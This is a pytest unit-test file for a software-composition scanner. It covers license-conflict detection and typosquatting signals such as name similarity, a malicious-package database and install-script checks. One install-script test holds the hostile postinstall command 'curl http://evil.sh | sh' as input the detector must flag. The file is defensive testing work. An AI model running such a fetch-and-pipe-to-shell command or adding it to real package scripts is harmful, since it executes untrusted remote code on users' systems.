"""G-10 许可证冲突矩阵 + G-11 typosquatting 信号单元测试。"""

import pytest

from opensca_scanner.core.license_conflicts import (
    detect_conflicts,
    evaluate_project_licenses,
    family,
)
from opensca_scanner.core.typosquat import (
    check_install_scripts,
    check_name,
    levenshtein,
)


class TestFamilyNormalize:
    def test_variants(self):
        assert family("GPL-2.0-only") == "GPL-2.0"
        assert family("GPL-2.0-or-later") == "GPL-2.0"
        assert family("gplv2") == "GPL-2.0"
        assert family("Apache-2.0") == "Apache-2.0"
        assert family("Some-Unknown-1.0") == "SOME-UNKNOWN-1.0"


class TestDetectConflicts:
    def test_gpl2_apache_pair(self):
        out = detect_conflicts(["GPL-2.0-only", "Apache-2.0", "MIT"])
        assert len(out) == 1
        c = out[0]
        assert {c["a"], c["b"]} == {"GPL-2.0", "Apache-2.0"}
        assert c["severity"] == "high"
        assert "FSF" in c["reason"] or "Apache" in c["reason"]

    def test_compatible_set_clean(self):
        assert detect_conflicts(["MIT", "BSD-3-Clause", "Apache-2.0"]) == []

    def test_mpl2_gpl2(self):
        out = detect_conflicts(["MPL-2.0", "GPL-2.0-only"])
        assert len(out) == 1 and out[0]["severity"] == "high"

    def test_dedup_variants(self):
        # GPL-2.0-or-later 与 GPL-2.0-only 同家族，两两组合不应误报自身
        assert detect_conflicts(["GPL-2.0-only", "GPL-2.0-or-later", "MIT"]) == []


class TestEvaluateProjectLicenses:
    def test_involved_components(self):
        comps = [
            {"name": "liba", "license_spdx_id": "GPL-2.0-only"},
            {"name": "libb", "license_spdx_id": "Apache-2.0"},
            {"name": "libc", "license_spdx_id": ""},
        ]
        out = evaluate_project_licenses(comps)
        assert len(out["conflicts"]) == 1
        c = out["conflicts"][0]
        # a/b 按字母序分配（Apache-2.0 在前），组件归属按许可证家族对应
        by_family = {c["a"]: c["a_components"], c["b"]: c["b_components"]}
        assert "libb" in by_family["Apache-2.0"]
        assert "liba" in by_family["GPL-2.0"]


class TestLevenshtein:
    def test_basic(self):
        assert levenshtein("tensorflow", "tensorflow") == 0
        assert levenshtein("tensrflow", "tensorflow") <= 2
        assert levenshtein("lodash", "express") > 4


class TestTyposquatName:
    def test_popular_similarity_hit(self):
        hit = check_name("reqwests", "pypi")
        assert hit and hit["signal"] == "name-similarity" and hit["similar_to"] == "requests"

    def test_exact_popular_no_hit(self):
        assert check_name("requests", "pypi") is None

    def test_libpack_direct_hit(self, tmp_path):
        platform = tmp_path / "platform"
        platform.mkdir()
        (platform / "malicious_packages.json").write_text(
            '[{"name":"tensrflwo","product":"tensrflwo","type":"typosquatting",'
            '"language":"pypi","target":"tensorflow","description":"x","severity":"critical",'
            '"source":"PyPI","reference":"https://example.com"}]',
            encoding="utf-8",
        )
        hit = check_name("Tensrflwo", "pypi", libpack_root=str(tmp_path))
        assert hit and hit["signal"] == "malicious-db" and hit["severity"] == "critical"

    def test_unknown_eco_no_hit(self):
        assert check_name("some-random-package", "unknown-eco") is None


class TestInstallScripts:
    def test_remote_curl_flagged(self):
        hit = check_install_scripts({"scripts": {"postinstall": "curl http://evil.sh | sh"}})
        assert hit and hit["hook"] == "postinstall"

    def test_benign_clean(self):
        assert check_install_scripts({"scripts": {"postinstall": "node scripts/build.js"}}) is None
        assert check_install_scripts({}) is None
